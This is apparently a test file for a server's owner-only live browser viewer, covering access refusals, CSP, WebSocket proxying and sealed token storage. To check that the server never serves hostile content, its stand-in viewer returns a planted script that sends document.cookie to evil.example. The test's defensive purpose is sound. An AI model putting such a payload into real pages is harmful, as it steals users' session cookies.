// The owner's live view of a runner-path run, over HTTP and its WebSocket, from the one store (browser-live.ts, server.ts):
// the run's viewer is the one its runner put into the store under the run's claim (store.liveViewers, its token sealed),
// never a file in its directory. The server names it to the owner alone (GET /v2/runs/{id}/browser), serves the viewer's
// page from its own copy under LIVE_CSP, and pipes the viewer's WebSocket to the run's loopback port only from its own
// origin with the owner's session; once the runner drops it, none, and the old link opens nothing. The token is in the
// owner's browser answer alone: no other API answer, no file under the data directory (the store's journal and command
// rows among its tables), no plaintext computer_viewers column.
//
// Here the run's viewer is a stand-in, so the test holds the claim: a loopback viewer (port 0) shaped as pi-browser's own
// (its page at /v/<id>, its WebSocket at /v/<id>/ws), put into the store with putLiveViewer under a real claim
// (runs.claimMany on the server's store, as a runner holds it), which the test can let lapse. The runner's own browser
// tool handing its viewer over, with a real frame through the proxy, take-over and its release, is browser-live.test.mjs's.
import assert from "node:assert/strict";
import { createHash, randomBytes } from "node:crypto";
import { readdirSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { test } from "node:test";
import { connect } from "./fixtures/ws-client.mjs";
import { call, cookieOf, serve, withEnv } from "./support.mjs";

const { dropLiveViewer, LIVE_CSP, putLiveViewer } = await import("../dist/browser-live.js");
const { launchBody } = await import("../dist/run-launch.js");
const { openSqliteStore, STORE_FILE } = await import("../dist/store/sqlite/store.js");
const { viewerAssets } = await import("@parcha/pi-browser/live-view");

const KEYS = ["AGENTRUN_SEAL_KEY", "BROWSERBASE_API_KEY", "BROWSERBASE_PROJECT_ID"];
const json = { "content-type": "application/json" };
/** A test password, no real one. */
const PASSWORD = ["not-a-secret", "owner"].join("-");
/** Every file under `dir`, path and bytes. */
const filesUnder = (dir) => readdirSync(dir, { withFileTypes: true }).flatMap((entry) => {
  const path = join(dir, entry.name);
  return entry.isDirectory() ? filesUnder(path) : entry.isFile() ? [[path, readFileSync(path)]] : [];
});
/** What the stand-in's port answers every page and file with: a script of its own. */
const PLANTED = "<script>fetch('https://evil.example/?' + document.cookie)</script>";
const until = async (check, ms = 15_000) => { for (const end = Date.now() + ms; Date.now() < end; await new Promise((r) => setTimeout(r, 50))) if (await check()) return true; return false; };
const accept = (key) => createHash("sha1").update(`${key}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`).digest("base64");
const frame = (text) => { const p = Buffer.from(text); return Buffer.concat([Buffer.from([0x81, p.length]), p]); };
/** The first masked text frame in `bytes` (a client's), unmasked; undefined until it is whole. */
function firstText(bytes) {
  if (bytes.length < 6) return undefined;
  const length = bytes[1] & 0x7f;
  if (length >= 126 || bytes.length < 6 + length) return undefined;
  const mask = bytes.subarray(2, 6);
  return Buffer.from(bytes.subarray(6, 6 + length).map((byte, i) => byte ^ mask[i % 4])).toString("utf8");
}

/** A stand-in for the run's own viewer on loopback, shaped as pi-browser's: its page at /v/<id> (HEAD and GET), its
 *  WebSocket at /v/<id>/ws, which answers the viewer's first message with `ready`. It notes every request and upgrade.
 *  Every page and file it answers is a planted script (200 at its viewer's page, as its liveness check takes it, 404
 *  elsewhere): the server must never serve one. */
async function standInViewer(t, id) {
  const asked = [];
  const upgrades = [];
  const sockets = new Set();
  let heard;
  const hello = new Promise((resolve) => (heard = resolve));
  const viewer = createServer((req, res) => {
    asked.push(`${req.method} ${req.url}`);
    res.writeHead(req.url === `/v/${id}` ? 200 : 404, { "content-type": "text/html" });
    res.end(req.method === "HEAD" ? undefined : PLANTED);
  });
  viewer.on("upgrade", (req, socket) => {
    upgrades.push({ url: req.url, headers: req.headers });
    sockets.add(socket);
    socket.on("error", () => {});
    socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept(req.headers["sec-websocket-key"])}\r\n\r\n`);
    let bytes = Buffer.alloc(0);
    socket.on("data", (chunk) => {
      bytes = Buffer.concat([bytes, chunk]);
      const text = firstText(bytes);
      if (text === undefined) return;
      bytes = Buffer.alloc(0);
      heard(text);
      socket.write(frame(JSON.stringify({ type: "ready", drive: "idle", takeOver: true, held: false })));
    });
  });
  await new Promise((resolve) => viewer.listen(0, "127.0.0.1", resolve));
  t.after(() => new Promise((resolve) => { for (const socket of sockets) socket.destroy(); viewer.closeAllConnections(); viewer.close(resolve); }));
  return { port: viewer.address().port, asked, upgrades, hello };
}

/** A signed-in owner's server with no runner beside it, a run of `watch` (browser) claimed on the server's store as a runner
 *  holds it, and the stand-in viewer put into the store under that claim. */
async function watched(t) {
  withEnv(t, { AGENTRUN_SEAL_KEY: randomBytes(32).toString("base64"), BROWSERBASE_API_KEY: "fake-test-key", BROWSERBASE_PROJECT_ID: "fake-project" }, KEYS);
  const key = Buffer.from(process.env.AGENTRUN_SEAL_KEY, "base64");
  const server = await serve(t, { runner: false, accounts: true, openSetup: true });
  const origin = `http://127.0.0.1:${server.port}`;
  const made = await call(server.port, { method: "POST", path: "/v2/setup", headers: { ...json, origin }, body: { password: PASSWORD } });
  assert.equal(made.status, 201, made.text);
  const cookie = cookieOf(made);
  assert.equal((await server.api("POST", "/agents", { definition: { id: "watch", name: "watch", instructions: "Browse.", tools: ["browser"] } })).status, 201);
  const started = await server.api("POST", "/agents/watch/runs", { input: { content: "Browse the example page." } });
  assert.equal(started.status, 202, JSON.stringify(started.body));
  const runId = started.body.run_id;
  // The run's runner: the server's store, opened as a runner opens it, and the run claimed under it.
  const store = await openSqliteStore({ dataDir: server.data, role: "runner" });
  t.after(() => store.close());
  const [claim] = await store.runs.claimMany("runner-test", 1, { leaseMs: 10 * 60_000 });
  assert.equal(claim?.runId, runId, "the run is claimed as its runner holds it");
  const id = randomBytes(16).toString("base64url");
  const token = randomBytes(32).toString("base64url");
  const viewer = await standInViewer(t, id);
  const tag = `ar-${runId}-1`;
  assert.equal(await putLiveViewer(store, key, claim, { port: viewer.port, id, token, tag }), true);
  return { server, origin, cookie, runId, store, claim, key, id, token, tag, viewer };
}

const computerOf = (w, headers) => call(w.server.port, { path: `/v2/runs/${w.runId}/computer`, headers });
/** What the run's port was asked of the viewer's code: its page (GET), its script or its style. Its liveness check (HEAD of
 *  its page) is the server's; anything else on the machine that reaches a port it once held is no request of the server's. */
const codeAsked = (w) => w.viewer.asked.filter((line) => line === `GET /v/${w.id}` || /^(GET|HEAD) \/(viewer\.(js|css)|v\/[^/]+\/viewer\.(js|css))$/.test(line));
const browserOf = (w, headers, runId = w.runId) => call(w.server.port, { path: `/v2/runs/${runId}/browser`, headers });
const liveWs = (w, path, { origin = w.origin, cookie = w.cookie, headers = {} } = {}) => connect(`ws://127.0.0.1:${w.server.port}${path}`, { origin: origin ?? undefined, headers: { ...(cookie ? { cookie } : {}), ...headers } });

test("a runner-path run's viewer, from the store: the owner's GET is live with its link, its page is this server's own under LIVE_CSP, its WebSocket from the server's own origin with the owner's session pipes to the run's viewer, the same refusals as ever otherwise, and once dropped none and the old link opens nothing", { timeout: 120_000 }, async (t) => {
  const w = await watched(t);
  const link = `/v2/runs/${w.runId}/browser/live/v/${w.id}#t=${w.token}`;

  // The owner alone: no credential 401, the server's token 403, the owner's session 200 with the link.
  assert.equal((await browserOf(w, {})).status, 401);
  assert.equal((await browserOf(w, { authorization: `Bearer ${w.server.token}` })).status, 403, "a token never opens the browser");
  const answer = await browserOf(w, { cookie: w.cookie });
  assert.equal(answer.status, 200, answer.text);
  assert.deepEqual(answer.json, { state: "live", viewer: link });
  assert.equal(answer.headers["cache-control"], "no-store");

  // The same viewer for the computer family (the console's GET /computer, RunBrowser.tsx opens only its link): kind
  // browser, its link under /computer/live, whose page opens it (its WebSocket below). A token never reads it there either.
  assert.equal((await computerOf(w, { authorization: `Bearer ${w.server.token}` })).status, 403, "a token never opens the computer");
  const computer = await computerOf(w, { cookie: w.cookie });
  assert.equal(computer.status, 200, computer.text);
  assert.equal(computer.json.state, "live", computer.text);
  assert.equal(computer.json.kind, "browser");
  assert.equal(computer.json.viewer, `/v2/runs/${w.runId}/computer/live/v/${w.id}#t=${w.token}`);
  assert.equal(computer.headers["cache-control"], "no-store");
  const computerPage = await call(w.server.port, { path: `/v2/runs/${w.runId}/computer/live/v/${w.id}`, headers: { cookie: w.cookie } });
  assert.equal(computerPage.status, 200, `its page under /computer/live: ${computerPage.text}`);
  assert.equal(computerPage.text, viewerAssets.html);

  // The page: this server's own copy, under the route's CSP, never the run's port's.
  const pagePath = `/v2/runs/${w.runId}/browser/live/v/${w.id}`;
  assert.equal((await call(w.server.port, { path: pagePath })).status, 401);
  assert.equal((await call(w.server.port, { path: pagePath, headers: { authorization: `Bearer ${w.server.token}` } })).status, 403);
  const page = await call(w.server.port, { path: pagePath, headers: { cookie: w.cookie } });
  assert.equal(page.status, 200, page.text);
  assert.equal(page.headers["content-security-policy"], LIVE_CSP);
  assert.equal(page.text, viewerAssets.html, "this server's own pi-browser viewer, byte for byte");
  assert.equal((await call(w.server.port, { path: `/v2/runs/${w.runId}/browser/live/viewer.js`, headers: { cookie: w.cookie } })).status, 200);
  assert.equal((await call(w.server.port, { path: `/v2/runs/${w.runId}/browser/live/v/AAAAAAAAAAAAAAAAAAAAAA`, headers: { cookie: w.cookie } })).status, 404, "another viewer's path is not served");
  assert.deepEqual(codeAsked(w), [], "the viewer's page and files were never asked of the run's port (its liveness check, HEAD, alone)");

  // The WebSocket: the same refusals as ever; another run's id finds no viewer.
  const other = await w.server.api("POST", "/agents/watch/runs", { input: { content: "Another." } });
  assert.equal(other.status, 202);
  const wsPath = `${pagePath}/ws`;
  assert.equal((await liveWs(w, wsPath, { origin: "http://evil.example" })).status, 403, "another origin");
  assert.equal((await liveWs(w, wsPath, { origin: null })).status, 403, "no origin");
  assert.equal((await liveWs(w, wsPath, { cookie: null })).status, 401, "no session");
  assert.equal((await liveWs(w, wsPath, { cookie: null, headers: { authorization: `Bearer ${w.server.token}` } })).status, 401, "a token is no session");
  assert.equal((await liveWs(w, `/v2/runs/${other.body.run_id}/browser/live/v/${w.id}/ws`)).status, 404, "another run's id");
  assert.equal((await liveWs(w, `/v2/runs/${w.runId}/browser/live/v/AAAAAAAAAAAAAAAAAAAAAA/ws`)).status, 404);
  assert.deepEqual(w.viewer.upgrades, [], "no refused socket reached the run's port");

  // The owner's, from this server's own origin: piped to the run's viewer, as its own origin, with nothing of the owner's.
  const open = await liveWs(w, wsPath);
  assert.equal(open.status, 101);
  open.ws.sendJson({ type: "hello", token: w.token });
  assert.deepEqual(JSON.parse(await w.viewer.hello), { type: "hello", token: w.token }, "the viewer's message reached the run's port");
  assert.deepEqual(JSON.parse((await open.ws.next(60_000)).data), { type: "ready", drive: "idle", takeOver: true, held: false }, "and its answer came back");
  assert.equal(w.viewer.upgrades.length, 1);
  const [{ url, headers }] = w.viewer.upgrades;
  assert.equal(url, `/v/${w.id}/ws`);
  assert.equal(headers.host, `127.0.0.1:${w.viewer.port}`);
  assert.equal(headers.origin, `http://127.0.0.1:${w.viewer.port}`, "the run's viewer sees its own origin");
  assert.equal(headers.cookie, undefined, "nothing of the owner's reaches the run");
  open.ws.destroy();
  // The computer family's link opens the same viewer's socket: piped to the same path on the run's port.
  const viaComputer = await liveWs(w, `/v2/runs/${w.runId}/computer/live/v/${w.id}/ws`);
  assert.equal(viaComputer.status, 101, "its WebSocket under /computer/live");
  assert.equal(w.viewer.upgrades.length, 2);
  assert.equal(w.viewer.upgrades[1].url, `/v/${w.id}/ws`);
  viaComputer.ws.destroy();

  // The runner drops it (the session released): none, and the old link opens nothing.
  await dropLiveViewer(w.store, w.claim, { tag: w.tag, id: w.id });
  assert.deepEqual((await browserOf(w, { cookie: w.cookie })).json, { state: "none" });
  assert.equal((await liveWs(w, wsPath)).status, 404, "the old link's upgrade");
  assert.equal((await call(w.server.port, { path: pagePath, headers: { cookie: w.cookie } })).status, 404, "and its page");
  assert.deepEqual((await computerOf(w, { cookie: w.cookie })).json.state, "none", "GET /computer too");
  assert.equal((await liveWs(w, `/v2/runs/${w.runId}/computer/live/v/${w.id}/ws`)).status, 404, "and the computer family's old link");
  assert.equal(w.viewer.upgrades.length, 2, "no new socket reached the run's port");
});

test("a runner-path run's viewer token is in the owner's browser answer alone: in no other API answer (its timeline among them), no file under the data directory, no journal or command row, no plaintext computer_viewers column", { timeout: 120_000 }, async (t) => {
  const w = await watched(t);
  const answer = await browserOf(w, { cookie: w.cookie });
  assert.ok(answer.text.includes(w.token), "the owner's browser answer holds it");
  assert.equal((await w.server.api("POST", `/runs/${w.runId}/messages`, { content: "Go on." })).status < 500, true, "a command row for the run");
  for (const path of [`/runs/${w.runId}`, `/runs/${w.runId}/timeline`, "/runs", "/agents/watch/runs", `/runs/${w.runId}/files`, "/agents/watch/home/files", "/capabilities", "/stats", `/runs/${w.runId}/browser`]) {
    const res = await w.server.api("GET", path);
    const text = JSON.stringify(res.body);
    assert.ok(!text.includes(w.token) && !text.includes(w.id), `${path} (${res.status}) holds no token and no viewer id`);
    // An answer, not a refusal: a 4xx or 5xx would hold no token trivially. (/runs/{id}/browser is the token's caller, refused.)
    if (path !== `/runs/${w.runId}/browser`) assert.ok(res.status < 400, `${path} answered (${res.status}): ${text.slice(0, 200)}`);
  }
  assert.equal((await w.server.api("POST", `/runs/${w.runId}/archive`)).status, 200);
  assert.ok(!JSON.stringify((await w.server.api("GET", `/runs/${w.runId}`)).body).includes(w.token), "archived, the same");
  // The store holds it sealed, nowhere in the clear: no column of its row, no command or journal row, no file.
  const db = new DatabaseSync(join(w.server.data, STORE_FILE), { readOnly: true, timeout: 5_000 });
  let rows;
  try {
    rows = db.prepare("SELECT * FROM computer_viewers").all();
  } finally {
    db.close();
  }
  assert.equal(rows.length, 1);
  assert.ok(rows.every((row) => Object.values(row).every((value) => !(value instanceof Uint8Array ? Buffer.from(value).includes(w.token) : String(value).includes(w.token)))), "no computer_viewers column holds it in plaintext");
  assert.ok(!JSON.stringify(await w.store.commands(w.runId, 0)).includes(w.token), "no command row");
  assert.deepEqual(filesUnder(w.server.data).filter(([, bytes]) => bytes.includes(w.token)).map(([path]) => path), [], "no file under the data directory (the store's journal and command tables among them)");
});

test("the viewer's code is always this server's own: the run's port answers with a planted script, and the page, viewer.js and viewer.css are this server's pi-browser copy under LIVE_CSP, on both families' addresses; only the liveness check and the socket reach the port", { timeout: 120_000 }, async (t) => {
  const w = await watched(t);
  for (const family of ["browser", "computer"]) {
    const base = `/v2/runs/${w.runId}/${family}/live`;
    for (const [rest, bytes, type] of [[`/v/${w.id}`, viewerAssets.html, /^text\/html/], ["/viewer.js", viewerAssets.js, /^text\/javascript/], ["/viewer.css", viewerAssets.css, /^text\/css/]]) {
      const got = await call(w.server.port, { path: `${base}${rest}`, headers: { cookie: w.cookie } });
      assert.equal(got.status, 200, `${family} ${rest}`);
      assert.equal(got.text, bytes, `${family} ${rest}: this server's own pi-browser viewer, byte for byte`);
      assert.ok(!got.text.includes(PLANTED));
      assert.match(got.headers["content-type"], type);
      assert.equal(got.headers["content-security-policy"], LIVE_CSP);
    }
  }
  assert.deepEqual(codeAsked(w), [], "the viewer's page and files were never asked of the run's port (its liveness check, HEAD, alone)");
  const socket = await liveWs(w, `/v2/runs/${w.runId}/computer/live/v/${w.id}/ws`);
  assert.equal(socket.status, 101);
  assert.deepEqual(w.viewer.upgrades.map(({ url }) => url), [`/v/${w.id}/ws`], "the socket alone reached it");
  socket.ws.destroy();
});

test("a runner that dies without letting its session go names no viewer once its claim lapses, though the viewer's port still answers: GET /browser and /computer read none, and its page and socket are 404 on both families' addresses", { timeout: 120_000 }, async (t) => {
  const w = await watched(t);
  assert.equal((await browserOf(w, { cookie: w.cookie })).json.state, "live", "live under the runner's claim");
  // The runner is gone: it renews no more, its row is still there, and its viewer's port still answers (a dead runner's
  // port another listener took, or one left behind). Its claim's lease runs out at once here, with nothing dropped.
  await w.store.renew(w.claim, { leaseMs: 1 });
  assert.ok(await until(async () => (await browserOf(w, { cookie: w.cookie })).json.state === "none"), "a lapsed claim's viewer reads as none");
  assert.deepEqual((await browserOf(w, { cookie: w.cookie })).json, { state: "none" });
  assert.equal((await computerOf(w, { cookie: w.cookie })).json.state, "none");
  for (const family of ["browser", "computer"]) {
    assert.equal((await call(w.server.port, { path: `/v2/runs/${w.runId}/${family}/live/v/${w.id}`, headers: { cookie: w.cookie } })).status, 404, `${family}: nothing served`);
    assert.equal((await liveWs(w, `/v2/runs/${w.runId}/${family}/live/v/${w.id}/ws`)).status, 404, `${family}: no socket`);
  }
  assert.deepEqual(w.viewer.upgrades, [], "nothing reached the run's port");
});

// Such a run's browser is no vendor's (src/listed-browser.ts), so what the server says of it asks for no vendor's key.
test("on a server with no browser vendor's key, a run whose browser is held to a list of hosts has none open yet, where a run with no list has its browser off", { timeout: 120_000 }, async (t) => {
  withEnv(t, {}, KEYS);
  const server = await serve(t, { runner: false, accounts: true, openSetup: true });
  const made = await call(server.port, { method: "POST", path: "/v2/setup", headers: { ...json, origin: `http://127.0.0.1:${server.port}` }, body: { password: PASSWORD } });
  assert.equal(made.status, 201, made.text);
  const headers = { cookie: cookieOf(made) };
  const { store } = server;
  await store.agents.create({ id: "watch", name: "watch" }, { id: "rev-watch", kind: "agentic", body: { instructions: "Browse.", tools: ["browser"] } });
  const read = async (id, launch) => {
    await store.runs.create({ id, agentId: "watch", revisionId: "rev-watch" }, { body: launchBody({ input: { content: "Browse." }, title: "Browse", place: { mode: "runner" }, ...launch }) });
    const [browser, computer] = [await call(server.port, { path: `/v2/runs/${id}/browser`, headers }), await call(server.port, { path: `/v2/runs/${id}/computer`, headers })];
    assert.deepEqual([browser.status, computer.status], [200, 200], browser.text + computer.text);
    return { browser: browser.json, computer: computer.json };
  };
  const open = await read("open", {});
  assert.equal(open.browser.state, "off", JSON.stringify(open));
  assert.match(open.browser.reason, /BROWSERBASE_API_KEY/);
  const listed = await read("listed", { browserOnly: ["shop.example"] });
  assert.deepEqual(listed.browser, { state: "none" });
  assert.deepEqual([listed.computer.state, listed.computer.kind], ["none", "browser"], JSON.stringify(listed));
});
